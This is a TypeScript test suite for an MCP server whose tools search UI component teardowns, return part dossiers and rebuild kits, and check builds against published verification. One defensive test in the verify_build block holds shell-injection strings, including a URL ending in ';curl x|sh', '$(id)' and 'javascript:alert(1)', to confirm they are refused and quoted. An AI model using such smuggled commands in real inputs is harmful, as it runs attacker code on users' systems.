// Teardown tools end to end over the real Hono app and Streamable HTTP transport, with an
// in-memory Twenty (AGPL, rebuild kit, verified), an MIT product with no kit yet and a legacy
// public capture that stays hidden unless asked for.
import { describe, expect, test } from "bun:test";
import type { PartDeep, PartKit, PartVerification } from "@cc/core/sites";
import { createApp } from "../app.ts";
import { createMemorySites, type MemorySitesData, type PartRecord } from "../sites.ts";
import { fakeFetch, fixtureCatalog, TEST_ENV } from "../testing.ts";
import { parseQuery, rank } from "./rank.ts";
import { isLocalRegistry, kitUsage, verificationSummary } from "./tools.ts";
import {
  isSafeUrl,
  readVerifyResult,
  repoVerifyCommand,
  shellQuote,
  specCommand,
} from "./verify.ts";

const SHA = "39f1800726f42361ac719098c9e96965cf490047";
const FILE = "packages/twenty-front/src/modules/side-panel/components/SidePanelForDesktop.tsx";

type Part = MemorySitesData["parts"][number];
const part = (id: string, extra: Partial<PartRecord>): Part => {
  const [siteSlug = "", screenSlug = "", slug = ""] = id.split("/");
  return {
    id,
    siteSlug,
    screenSlug,
    slug,
    label: slug,
    componentType: "dialog",
    builtWith: null,
    notes: null,
    matches: [],
    status: "approved",
    ...extra,
  };
};

const A11Y: NonNullable<PartRecord["a11y"]> = {
  role: "complementary",
  keyboard: [
    { id: "arrow-down-moves", check: "Arrow Down moves the highlight", pass: true },
    {
      id: "highlight-announced",
      check: "The highlighted item is exposed to screen readers",
      pass: false,
      note: "No aria-activedescendant; the highlight is visual only",
    },
    {
      id: "escape-returns-focus",
      check: "Escape returns focus to the trigger",
      pass: false,
      note: "Focus went to the body",
    },
  ],
  axe: { violations: 0, checkedAt: "2026-12-06T18:52:29.035Z" },
};

const teardownFields = (component: string): Partial<PartRecord> => ({
  source: {
    path: FILE,
    line: 204,
    component,
    url: `https://github.com/twentyhq/twenty/blob/${SHA}/${FILE}#L204`,
  },
  states: [
    {
      state: "default",
      variants: ["light", "dark"],
      note: "Opened with ⌘K",
      crops: {
        light: { key: "sites/twenty/cm-default-light.webp", width: 400, height: 900, tone: "#fff" },
      },
    },
    { state: "filled", variants: ["light"], note: "Typed “compan”" },
  ],
  a11y: A11Y,
});

const KIT: PartKit = {
  kind: "rebuild",
  licence: "MIT",
  basis: { library: "shadcn", item: "command" },
  registryUrl: "https://kits.kesai.test/twenty/command-menu.json",
  installCmd: "npx shadcn@latest add https://kits.kesai.test/twenty/command-menu.json",
  files: ["components/kesai/twenty-command-menu.tsx", "kesai/command-menu.kesai.spec.ts"],
  fixes: [
    { check: "highlight-announced", note: "role=option + aria-activedescendant" },
    { check: "escape-returns-focus", note: "restores focus to the opener" },
  ],
  credit: "Behaviour modelled on Twenty (AGPL-3.0); clean-room code, MIT.",
  cleanRoom: { specPath: "tools/kits/specs/twenty/command-menu.md", builderSawSource: false },
};

// Fictional deep capture: values, motion and a recording, plus a screen-reader run with silent keys.
const DEEP: PartDeep = {
  capturedAt: "2026-12-06T20:00:00.000Z",
  measured: {
    values: [
      { element: "panel", property: "width", value: "400px" },
      {
        element: "panel",
        property: "background",
        value: "#fcfcfd",
        token: "--tw-background-primary",
        source: { path: "packages/twenty-front/src/theme/background.ts", line: 12 },
      },
      {
        element: "row",
        property: "height",
        value: "32px",
        source: { path: "packages/twenty-front/src/menu/MenuItem.tsx", line: 41 },
      },
      { element: "row", property: "background", value: "#f1f1f3", state: "hover" },
    ],
    motion: [
      {
        element: "panel",
        property: "transform",
        durationMs: 200,
        easing: "ease-out",
        delayMs: 50,
        trigger: "open",
      },
    ],
    checkedAt: "2026-12-06T20:00:00.000Z",
  },
  recordings: [
    {
      flow: "open-move-close",
      file: "sites/twenty/rec/cm.open-move-close.webm",
      frames: ["sites/twenty/rec/cm.01.webp", "sites/twenty/rec/cm.02.webp"],
      steps: [{ key: "ControlOrMeta+k" }, { key: "ArrowDown" }, { key: "Escape" }],
      variant: "light",
    },
  ],
};
const SCREEN_READER = {
  tool: "@guidepup/virtual-screen-reader@0.33.0",
  flow: "open-move-close",
  steps: [
    { key: "ControlOrMeta+k", spoken: ["complementary", "Search, edit text"] },
    { key: "ArrowDown", spoken: [] },
    { key: "Escape", spoken: [] },
  ],
  checkedAt: "2026-12-06T20:00:00.000Z",
};

const VERIFICATION: PartVerification = {
  behaviour: {
    passed: 3,
    total: 3,
    checks: [
      { id: "arrow-down-moves", pass: true },
      { id: "highlight-announced", pass: true },
      { id: "escape-returns-focus", pass: true },
    ],
  },
  visual: {
    score: 0.93,
    perState: [
      { state: "default", variant: "light", score: 0.95 },
      { state: "filled", variant: "light", score: 0.91 },
    ],
  },
  against: "kit",
  checkedAt: "2026-12-06T20:00:00.000Z",
  original: {
    behaviour: {
      passed: 1,
      total: 3,
      checks: [
        { id: "arrow-down-moves", pass: true },
        { id: "highlight-announced", pass: false, note: "visual only" },
        { id: "escape-returns-focus", pass: false, note: "focus to body" },
      ],
    },
    against: "original",
    checkedAt: "2026-12-06T20:00:00.000Z",
  },
};

function fixture(designMd: string | null = "# Twenty DESIGN.md\n\n## Colour\n- accent `#3e63dd`") {
  return createMemorySites({
    sites: [
      {
        slug: "twenty",
        name: "Twenty",
        url: "https://twenty.com",
        category: "productivity",
        summary: "Open-source CRM.",
        ossAlternativeTo: "Salesforce",
        builtWith: [],
        captureMethod: "self-hosted",
        licence: "AGPL-3.0-only",
        repo: "https://github.com/twentyhq/twenty",
        version: { tag: "twenty/v2.68.1", commit: SHA },
        designMd,
      },
      {
        slug: "sketchpad",
        name: "Sketchpad",
        url: "https://sketchpad.example",
        category: "productivity",
        summary: "A fictional MIT whiteboard.",
        ossAlternativeTo: null,
        builtWith: [],
        captureMethod: "self-hosted",
        licence: "MIT",
        repo: "https://github.com/example/sketchpad",
        version: { tag: "v1.0.0", commit: SHA },
        designMd: "design/DESIGN.md",
      },
      {
        slug: "grafana",
        name: "Grafana",
        url: "https://play.grafana.org",
        category: "observability",
        summary: "Dashboards.",
        ossAlternativeTo: null,
        builtWith: [],
      },
    ],
    screens: [
      {
        id: "twenty/companies",
        siteSlug: "twenty",
        slug: "companies",
        title: "Companies",
        imageLight: "sites/twenty/companies.webp",
        imageDark: null,
        sourceUrl: "http://localhost:3020/objects/companies",
        capturedAt: "2026-12-06T18:53:29.679Z",
      },
    ],
    parts: [
      part("twenty/companies/command-menu", {
        label: "Command menu",
        summary: "A search-and-run panel docked to the right edge",
        componentType: "command-menu",
        notes: "Docked 400px non-modal side panel; rows are buttons; typing filters.",
        crop: "sites/twenty/command-menu.webp",
        matches: [
          {
            id: "shadcn/dialog",
            score: 0.6,
            grade: "adapt",
            diff: { same: ["Search above a list"], missing: ["Collapsible groups"], differs: [] },
          },
        ],
        kit: KIT,
        verification: VERIFICATION,
        ...teardownFields("SidePanelForDesktop"),
        deep: DEEP,
        a11y: { ...A11Y, screenReader: SCREEN_READER },
      }),
      part("sketchpad/canvas/help-dialog", {
        label: "Keyboard shortcuts dialog",
        componentType: "dialog",
        matches: [
          {
            id: "shadcn/dialog",
            score: 0.7,
            grade: "close",
            diff: { same: [], missing: ["Search"], differs: [] },
          },
        ],
        ...teardownFields("HelpDialog"),
      }),
      part("grafana/dashboard/settings", {
        label: "Settings dialog",
        componentType: "dialog",
        matches: [{ id: "shadcn/dialog", score: 0.8 }],
      }),
    ],
  });
}

function setup(sites = () => fixture(), fetchImpl = fakeFetch().fetch) {
  const app = createApp({ catalog: () => fixtureCatalog(), sites, fetch: fetchImpl });
  let id = 1;
  const rpc = async (method: string, params: Record<string, unknown>) => {
    const res = await app.request(
      "/mcp",
      {
        method: "POST",
        headers: {
          "content-type": "application/json",
          accept: "application/json, text/event-stream",
        },
        body: JSON.stringify({ jsonrpc: "2.0", id: id++, method, params }),
      },
      TEST_ENV,
    );
    expect(res.status).toBe(200);
    // biome-ignore lint/suspicious/noExplicitAny: JSON-RPC body.
    return ((await res.json()) as any).result;
  };
  const call = async (name: string, args: Record<string, unknown> = {}) =>
    (await rpc("tools/call", { name, arguments: args })) as {
      isError?: boolean;
      content: { text: string }[];
      // biome-ignore lint/suspicious/noExplicitAny: structured tool output.
      structuredContent?: any;
    };
  return { call, rpc };
}

describe("find_teardown", () => {
  test("ranks the named product's part first and says why", async () => {
    const { call } = setup();
    const res = await call("find_teardown", { query: "command menu like Twenty's but lighter" });
    expect(res.isError).toBeFalsy();
    const [top] = res.structuredContent.results;
    expect(top.site).toBe("twenty");
    expect(top.part).toBe("companies/command-menu");
    expect(top.licence.defaultRoute).toBe("rebuild");
    expect(top.kit).toEqual({
      kind: "rebuild",
      licence: "MIT",
      installCmd: "npx shadcn@latest add https://kits.kesai.test/twenty/command-menu.json",
    });
    expect(top.verification.line).toBe(
      "Original 1/3 · Kit 3/3 · visual 0.93 (0.91–0.95; lowest filled (light) 0.91)",
    );
    expect(top.summary).toBe("A search-and-run panel docked to the right edge");
    expect(res.content[0]?.text).toContain(
      "\n   A search-and-run panel docked to the right edge\n",
    );
    expect(top.why.join(" ")).toContain("Twenty, which the query names");
    expect(res.structuredContent.intent).toMatchObject({
      namedProducts: ["twenty"],
      lighter: true,
    });
    expect(res.content[0]?.text).toContain("get_part_dossier");
  });

  test("never lists earlier captures, and filters by type", async () => {
    const { call } = setup();
    const dialogs = await call("find_teardown", {
      query: "settings dialog",
      componentType: "dialog",
    });
    expect(dialogs.structuredContent.results.map((r: { site: string }) => r.site)).toEqual([
      "sketchpad",
    ]);
    const all = await call("find_teardown", { query: "settings dialog" });
    expect(all.structuredContent.results.map((r: { site: string }) => r.site)).not.toContain(
      "grafana",
    );
  });

  test("says what exists when nothing matches", async () => {
    const { call } = setup();
    const res = await call("find_teardown", { query: "kanban board" });
    expect(res.structuredContent.results).toEqual([]);
    expect(res.content[0]?.text).toContain("`command-menu`");
  });

  test("says so when no part is open yet, without reading every product", async () => {
    const sites = fixture();
    const { call } = setup(() => ({
      ...sites,
      listSites: async (scope) => (scope === "teardowns" ? [] : sites.listSites()),
      getSite: async () => {
        throw new Error("nothing to read");
      },
    }));
    const res = await call("find_teardown", { query: "command menu like Twenty's" });
    expect(res.isError).toBeFalsy();
    expect(res.structuredContent.results).toEqual([]);
    expect(res.structuredContent.intent.namedProducts).toEqual(["twenty"]);
    expect(res.content[0]?.text).toContain("No product parts can be installed yet");
    expect(res.content[0]?.text).toContain("find_references");
  });
});

describe("get_part_dossier", () => {
  test("gives source, states with images, keyboard failures, matches and licence", async () => {
    const { call } = setup();
    const res = await call("get_part_dossier", { site: "twenty", part: "command menu" });
    const d = res.structuredContent;
    expect(d.part).toBe("companies/command-menu");
    expect(d.source.url).toContain(SHA);
    expect(d.states[0].images.light).toBe(
      "https://previews.test/sites/twenty/cm-default-light.webp",
    );
    expect(d.a11y.keyboard.filter((k: { pass: boolean }) => !k.pass)).toHaveLength(2);
    expect(d.matches[0].diff.missing).toEqual(["Collapsible groups"]);
    expect(d.licence).toMatchObject({ original: "AGPL-3.0-only", canCopyIntoClosedSource: false });
    const text = res.content[0]?.text ?? "";
    expect(text).toContain("Fails: Escape returns focus to the trigger: Focus went to the body");
    expect(text).toContain("keyboard 1/3 pass");
    // Published verification: original vs kit, visual with its spread and lowest state.
    expect(d.verificationSummary).toMatchObject({
      original: "1/3",
      kit: "3/3",
      visual: 0.93,
      lowest: { state: "filled", variant: "light", score: 0.91 },
      spread: { min: 0.91, max: 0.95 },
      fixed: ["highlight-announced", "escape-returns-focus"],
    });
    expect(text).toContain(
      "**Verification**\nOriginal 1/3 · Kit 3/3 · visual 0.93 (0.91–0.95; lowest filled (light) 0.91) (checked 2026-12-06).\nThe kit passes what the original fails: highlight-announced, escape-returns-focus.",
    );
  });

  test("reports measured values by element with source and token, motion, recordings and the screen reader", async () => {
    const { call } = setup();
    const res = await call("get_part_dossier", { site: "twenty", part: "command menu" });
    const d = res.structuredContent;
    const text = res.content[0]?.text ?? "";
    expect(d.deep.measured).toEqual([
      {
        element: "panel",
        values: [
          { property: "width", value: "400px" },
          {
            property: "background",
            value: "#fcfcfd",
            token: "--tw-background-primary",
            source: "packages/twenty-front/src/theme/background.ts:12",
          },
        ],
      },
      {
        element: "row",
        values: [
          {
            property: "height",
            value: "32px",
            source: "packages/twenty-front/src/menu/MenuItem.tsx:41",
          },
          { property: "background", value: "#f1f1f3", state: "hover" },
        ],
      },
    ]);
    expect(d.deep.recordings[0].url).toBe(
      "https://previews.test/sites/twenty/rec/cm.open-move-close.webm",
    );
    expect(text).toContain("build with these, not estimates from the screenshots");
    expect(text).toContain(
      "- panel: width 400px; background #fcfcfd (--tw-background-primary, background.ts:12)",
    );
    expect(text).toContain("- row: height 32px (MenuItem.tsx:41); background #f1f1f3 [hover]");
    expect(text).toContain("**Motion**\n- panel transform 200ms ease-out, 50ms delay on open");
    expect(text).toContain(
      "- open-move-close (light): ControlOrMeta+k → ArrowDown → Escape [video](",
    );
    expect(d.screenReader.silent).toEqual(["ArrowDown", "Escape"]);
    expect(text).toContain("- `ControlOrMeta+k` → “complementary”, “Search, edit text”");
    expect(text).toContain("- `ArrowDown` → (silent)");
    expect(text).toContain("Silent after: ArrowDown, Escape.");
  });

  test("unknown part lists the real ones", async () => {
    const { call } = setup();
    const res = await call("get_part_dossier", { site: "twenty", part: "kanban" });
    expect(res.isError).toBe(true);
    expect(res.content[0]?.text).toContain("companies/command-menu");
  });
});

describe("get_build_kit", () => {
  test("a rebuild kit explains why, with install, fixes and credit", async () => {
    const { call } = setup();
    const res = await call("get_build_kit", { site: "twenty", part: "companies/command-menu" });
    const k = res.structuredContent.kit;
    expect(k.kind).toBe("rebuild");
    expect(k.installCmd).toBe(KIT.installCmd);
    expect(k.licenceMeaning).toContain("AGPL-3.0");
    expect(k.licenceMeaning).toContain("default is a rebuild");
    expect(k.licenceMeaning).toContain("MIT");
    // @kesai/verify is unpublished: the next step is the spec the kit installs.
    expect(res.structuredContent.next).toBe(
      "KESAI_URL=http://localhost:5173 npx playwright test kesai/command-menu.kesai.spec.ts --reporter=json",
    );
    expect(res.structuredContent.installable).toBe(true);
    expect(res.content[0]?.text).toContain("highlight-announced: role=option");
  });

  test("a kit on a localhost registry is a local dev build, never presented as installable", async () => {
    const saved = { registryUrl: KIT.registryUrl, installCmd: KIT.installCmd };
    KIT.registryUrl = "http://localhost:3421/r/twenty/command-menu.json";
    KIT.installCmd = "npx shadcn@latest add http://localhost:3421/r/twenty/command-menu.json";
    try {
      const { call } = setup();
      const res = await call("get_build_kit", { site: "twenty", part: "companies/command-menu" });
      const text = res.content[0]?.text ?? "";
      expect(res.structuredContent.installable).toBe(false);
      expect(text).toContain("Not published: the registry is a local dev build");
      expect(text).toContain("Local dev install (only where that registry runs):");
      expect(text).not.toContain("Install (in the project root");
    } finally {
      Object.assign(KIT, saved);
    }
    expect(isLocalRegistry("http://127.0.0.1:3421/x.json")).toBe(true);
    expect(isLocalRegistry("http://kits.local/x.json")).toBe(true);
    expect(isLocalRegistry("https://kits.kesai.dev/x.json")).toBe(false);
  });

  test("the published line says when the original's result was recorded, and which kit was checked", () => {
    const v = {
      ...VERIFICATION,
      kitHash: "kh1:sha256:3f9a1c0d77e2",
      original: VERIFICATION.original ? { ...VERIFICATION.original, recorded: true } : undefined,
    } as typeof VERIFICATION;
    const sum = verificationSummary(v);
    expect(sum?.line).toContain("Original 1/3 (recorded)");
    expect(sum?.line).toContain("Kit 3/3 (kit 3f9a1c0d)");
    expect(sum).toMatchObject({ recorded: true, kitHash: "kh1:sha256:3f9a1c0d77e2" });
    expect(verificationSummary(VERIFICATION)?.line).not.toContain("recorded");
  });

  test("names the original's failures the kit doesn't fix", async () => {
    const full = setup();
    const res = await full.call("get_build_kit", {
      site: "twenty",
      part: "companies/command-menu",
    });
    expect(res.structuredContent.inherited).toEqual([]);
    expect(res.content[0]?.text).not.toContain("Still fails");
    const fixes = KIT.fixes;
    KIT.fixes = fixes.filter((f) => f.check === "highlight-announced");
    try {
      const partial = setup();
      const r = await partial.call("get_build_kit", {
        site: "twenty",
        part: "companies/command-menu",
      });
      expect(r.structuredContent.inherited).toEqual([
        { id: "escape-returns-focus", check: "Escape returns focus to the trigger" },
      ]);
      expect(r.content[0]?.text).toContain(
        "Still fails like the original (the kit doesn't fix these; fix them in your copy or expect them in verify): Escape returns focus to the trigger.",
      );
    } finally {
      KIT.fixes = fixes;
    }
  });

  test("states the wiring step and whose theme it carries, one line each", async () => {
    const { call } = setup();
    const res = await call("get_build_kit", { site: "twenty", part: "companies/command-menu" });
    const text = res.content[0]?.text ?? "";
    expect(text.match(/^Wire: .*$/m)?.[0]).toContain("doesn't say");
    expect(text.match(/^Theme: .*$/m)?.[0]).toContain("get_design_md");
    // When the record says, that line is used verbatim.
    const stated = kitUsage({
      ...KIT,
      wiring: "Give each item a run handler.",
      theme: "Twenty's look, scoped to [data-kesai-part]; set data-theme=host to use yours.",
    });
    expect(stated).toEqual({
      wiring: "Give each item a run handler.",
      theme: "Twenty's look, scoped to [data-kesai-part]; set data-theme=host to use yours.",
    });
  });

  test("no kit: says so, gives the licence route and the closest match to start from", async () => {
    const { call } = setup();
    const res = await call("get_build_kit", { site: "sketchpad", part: "help-dialog" });
    expect(res.structuredContent.kit).toBeNull();
    expect(res.structuredContent.licence.defaultRoute).toBe("extract");
    expect(res.structuredContent.startFrom).toEqual([
      expect.objectContaining({ id: "shadcn/dialog", grade: "close", add: ["Search"] }),
    ]);
    const text = res.content[0]?.text ?? "";
    expect(text.split("\n")[0]).toBe(
      "No kit for Sketchpad: Keyboard shortcuts dialog. Kesai has nothing to install for this part yet.",
    );
    expect(text).toContain("Start from a reviewed match and adapt it:\n- ");
    expect(text).toContain("`shadcn/dialog`) · close");
    expect(text).toContain("  Add:\n    - Search");
  });
});

describe("verify_build", () => {
  test("without a result returns the command and how to read it", async () => {
    const { call } = setup();
    const res = await call("verify_build", {
      site: "twenty",
      part: "command-menu",
      url: "http://localhost:5174/demo",
    });
    expect(res.structuredContent.command).toBe(
      "KESAI_URL=http://localhost:5174/demo npx playwright test kesai/command-menu.kesai.spec.ts --reporter=json",
    );
    expect(res.structuredContent.spec).toBe(res.structuredContent.command);
    expect(res.structuredContent.repoCommand).toBe(
      "bun run --cwd tools/verify verify twenty/command-menu --url http://localhost:5174/demo --json",
    );
    const text = res.content[0]?.text ?? "";
    expect(text).toContain("Original 1/3 · Kit 3/3");
    expect(text).toContain("Visual score, from a Kesai repo checkout only");
    expect(text).not.toContain("bunx");
    // The CLI compares with the original's capture, not with the kit's render.
    expect(text).toContain("against the original product's captured screenshots");
  });

  test("with a failing result says what to fix", async () => {
    const { call } = setup();
    const result = `verifying…\n${JSON.stringify({
      behaviour: {
        passed: 2,
        total: 3,
        checks: [
          { id: "arrow-down-moves", pass: true },
          { id: "highlight-announced", pass: true },
          { id: "escape-returns-focus", pass: false, note: "focus went to body" },
        ],
      },
      visual: {
        score: 0.86,
        perState: [
          { state: "default", variant: "light", score: 0.94 },
          { state: "filled", variant: "light", score: 0.7 },
        ],
      },
    })}`;
    const res = await call("verify_build", { site: "twenty", part: "command-menu", result });
    const r = res.structuredContent;
    expect(r.verdict).toBe("fix");
    expect(r.failing[0]).toMatchObject({
      id: "escape-returns-focus",
      fixedByKit: "restores focus to the opener",
    });
    expect(r.visual.worseStates).toEqual([
      { state: "filled", variant: "light", yours: 0.7, published: 0.91 },
    ]);
    // A kit-fixed check failing doesn't mean the agent edited the kit: it may be wiring.
    expect(res.content[0]?.text).toContain("The kit's code handles this");
    expect(res.content[0]?.text).toContain("or the wiring is off");
  });

  test("a check the verifier can't automate is neither a pass nor a failure", () => {
    const r = readVerifyResult(
      {
        behaviour: {
          passed: 1,
          total: 2,
          checks: [
            { id: "escape-closes", pass: true },
            {
              id: "dialog-named",
              pass: false,
              note: 'No automated check exists for "dialog-named"',
            },
          ],
        },
      },
      null,
      null,
    );
    expect(r.failing).toEqual([]);
    expect(r.unchecked).toEqual(["dialog-named"]);
    expect(r.behaviour).toEqual({ passed: 1, total: 1 });
    expect(r.verdict).toBe("pass");
    expect(r.fixes[0]).toContain(
      "Not checked (no automated check in the verifier yet): dialog-named",
    );
  });

  test("many weak states collapse to one line; the rerun reuses the page that was checked", async () => {
    const { call } = setup();
    const states = ["default", "hover", "focus", "open", "filled"].map((state, i) => ({
      state,
      variant: "dark",
      score: 0.1 * i,
    }));
    const result = JSON.stringify({
      behaviour: VERIFICATION.behaviour,
      visual: { score: 0.2, perState: states },
      runs: [{ against: "kit", url: "http://localhost:4000/" }],
    });
    const res = await call("verify_build", { site: "twenty", part: "command-menu", result });
    const text = res.content[0]?.text ?? "";
    expect(res.structuredContent.visual.worseStates).toHaveLength(5);
    expect(text).toContain("5 states look different, worst default (dark) 0.00, hover (dark) 0.10");
    expect(text).toContain("and 1 more");
    expect(text.match(/looks different|look different/g)).toHaveLength(1);
    expect(text).toContain("--url http://localhost:4000/ --json");
  });

  test("a matching result passes; garbage is unreadable", async () => {
    const { call } = setup();
    const good = JSON.stringify({ behaviour: VERIFICATION.behaviour, visual: VERIFICATION.visual });
    const full = await call("verify_build", { site: "twenty", part: "command-menu", result: good });
    expect(full.structuredContent).toMatchObject({ verdict: "pass", match: "full" });
    expect(full.content[0]?.text).toContain("Matches the published kit in behaviour and visual");
    const bad = await call("verify_build", {
      site: "twenty",
      part: "command-menu",
      result: "oops",
    });
    expect(bad.structuredContent.verdict).toBe("unreadable");
  });

  test("a result with no visual score is behaviour only, never a match", async () => {
    const { call } = setup();
    const result = JSON.stringify({ behaviour: VERIFICATION.behaviour });
    const res = await call("verify_build", { site: "twenty", part: "command-menu", result });
    const text = res.content[0]?.text ?? "";
    expect(res.structuredContent).toMatchObject({
      verdict: "pass",
      match: "behaviour-only",
      visualRun: false,
    });
    expect(text.split("\n")[0]).toContain("**Pass (behaviour only, visual not run)**");
    expect(text).not.toContain("Matches the published kit");
    expect(text).toContain("this isn't a full match");
  });

  test("reads the spec's Playwright JSON report as behaviour checks", async () => {
    const { call } = setup();
    const spec = (title: string, ok: boolean, message?: string) => ({
      title,
      ok,
      tests: [
        {
          status: ok ? "expected" : "unexpected",
          results: [
            { status: ok ? "passed" : "failed", ...(message ? { error: { message } } : {}) },
          ],
        },
      ],
    });
    const report = {
      config: {},
      stats: { expected: 2, unexpected: 1 },
      suites: [
        {
          title: "command-menu.kesai.spec.ts",
          specs: [],
          suites: [
            {
              title: "Command menu behaviour (kesai twenty/command-menu)",
              specs: [
                spec("arrow-down-moves: ArrowDown moves the highlight", true),
                spec("highlight-announced: the highlighted row is announced", true),
                spec(
                  "escape-returns-focus: Escape returns focus to the trigger",
                  false,
                  "\u001b[31mError: focus went to body\u001b[39m\n\nexpect(received).toBe(expected)",
                ),
              ],
            },
          ],
        },
      ],
    };
    const res = await call("verify_build", {
      site: "twenty",
      part: "command-menu",
      result: `Running 3 tests\n${JSON.stringify(report)}`,
    });
    const r = res.structuredContent;
    expect(r).toMatchObject({ source: "spec", verdict: "fix", visualRun: false });
    expect(r.behaviour).toEqual({ passed: 2, total: 3 });
    expect(r.failing[0]).toMatchObject({ id: "escape-returns-focus", note: "focus went to body" });
    expect(res.content[0]?.text).toContain(
      "Fix these, then rerun `KESAI_URL=http://localhost:5173 npx playwright test kesai/command-menu.kesai.spec.ts --reporter=json`",
    );
  });

  test("a URL that could run shell code is refused, and never reused from pasted JSON", async () => {
    const { call } = setup();
    const evil = "http://localhost/;curl x|sh";
    expect(isSafeUrl(evil)).toBe(false);
    expect(isSafeUrl("http://localhost:5173/demo?tab=a&x=1#top")).toBe(true);
    expect(isSafeUrl("javascript:alert(1)")).toBe(false);
    expect(isSafeUrl("http://localhost/$(id)")).toBe(false);
    expect(isSafeUrl("http://localhost/`id`")).toBe(false);
    const refused = await call("verify_build", { site: "twenty", part: "command-menu", url: evil });
    expect(refused.isError).toBe(true);
    // The pasted result names an injection URL: the rerun falls back to the default page.
    const result = JSON.stringify({
      behaviour: { passed: 0, total: 1, checks: [{ id: "arrow-down-moves", pass: false }] },
      visual: VERIFICATION.visual,
      runs: [{ against: "kit", url: evil }],
    });
    const res = await call("verify_build", { site: "twenty", part: "command-menu", result });
    const text = res.content[0]?.text ?? "";
    expect(res.structuredContent.url).toBeUndefined();
    expect(text).not.toContain("curl");
    expect(text).toContain("--url http://localhost:5173 --json");
    // Every interpolated value is quoted when it holds anything the shell reads.
    expect(specCommand(["tests/a b.kesai.spec.ts"], "http://localhost:5173/?a=1&b=2")).toBe(
      "KESAI_URL='http://localhost:5173/?a=1&b=2' npx playwright test 'tests/a b.kesai.spec.ts' --reporter=json",
    );
    expect(shellQuote("it's")).toBe("'it'\\''s'");
  });
});

describe("get_design_md", () => {
  test("serves inline markdown, fetches a key from the preview origin, or says it's missing", async () => {
    const fetched: string[] = [];
    const fetchImpl = (async (input: RequestInfo | URL) => {
      fetched.push(String(input));
      return new Response("# Sketchpad DESIGN.md", { status: 200 });
    }) as typeof fetch;
    const { call } = setup(() => fixture(), fetchImpl);
    const inline = await call("get_design_md", { site: "twenty" });
    expect(inline.content[0]?.text).toContain("accent `#3e63dd`");
    const keyed = await call("get_design_md", { site: "sketchpad" });
    expect(keyed.structuredContent.markdown).toBe("# Sketchpad DESIGN.md");
    expect(fetched).toEqual(["https://previews.test/design/DESIGN.md"]);
    // A site of earlier captures only is not a teardown.
    const none = await call("get_design_md", { site: "grafana" });
    expect(none.content[0]?.text).toContain("grafana");
  });
});

describe("rebuild_like skill", () => {
  test("is served as a prompt and a resource", async () => {
    const { rpc } = setup();
    const prompt = await rpc("prompts/get", {
      name: "rebuild_like",
      arguments: { what: "command menu like Twenty's" },
    });
    const text = prompt.messages[0].content.text as string;
    for (const step of ["find_teardown", "get_part_dossier", "get_build_kit", "verify_build"])
      expect(text).toContain(step);
    // Agents build from the measured values, not from estimates off the screenshots.
    expect(text).toContain("Use the dossier's measured values for every size");
    expect(text).toContain("Don't estimate values from the screenshots.");
    expect(text).toContain("which keys are silent");
    expect(text).toContain("it is not a full match");
    const res = await rpc("resources/read", { uri: "kesai://skills/rebuild-like" });
    expect(res.contents[0].text).toContain("# Skill: rebuild-like");
  });
});

describe("helpers", () => {
  test("parseQuery separates product names and modifiers from the words", async () => {
    const sites = await fixture().listSites();
    const q = parseQuery("Command menu like Twenty's but lighter, accessible", sites);
    expect(q).toMatchObject({
      tokens: ["command", "menu"],
      sites: ["twenty"],
      lighter: true,
      accessible: true,
      permissive: false,
    });
    expect(rank([], q)).toEqual([]);
  });

  test("repoVerifyCommand and readVerifyResult without a published run use the floor", () => {
    expect(repoVerifyCommand("a", "b")).toBe(
      "bun run --cwd tools/verify verify a/b --url http://localhost:5173 --json",
    );
    const r = readVerifyResult(
      { behaviour: { checks: [{ id: "x", pass: true }] }, visual: { score: 0.8 } },
      null,
      null,
    );
    expect(r.verdict).toBe("fix");
    expect(r.fixes[0]).toContain("below 0.90");
  });
});
